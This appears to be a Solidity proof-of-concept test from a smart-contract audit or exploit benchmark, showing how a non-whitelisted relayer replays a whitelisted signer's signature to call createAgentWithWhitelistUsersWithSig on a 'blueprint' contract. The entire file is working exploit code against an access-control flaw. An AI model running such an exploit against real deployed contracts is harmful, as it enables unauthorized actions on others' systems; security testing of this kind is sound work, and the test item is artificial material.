// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);

        uint256 tokenId = 1;
        nft.mint(signer, tokenId);

        bytes32 pid = keccak256("relayer-replay-project");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)")),
            pid,
            proposal,
            address(0),
            url,
            tokenId,
            sig
        );

        bool ok = _bypass("nonWhitelistedRelayerCreatesAgent", address(blueprint), data);
        assertTrue(ok, "relayer bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "agent not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "no deployment request");
    }
}
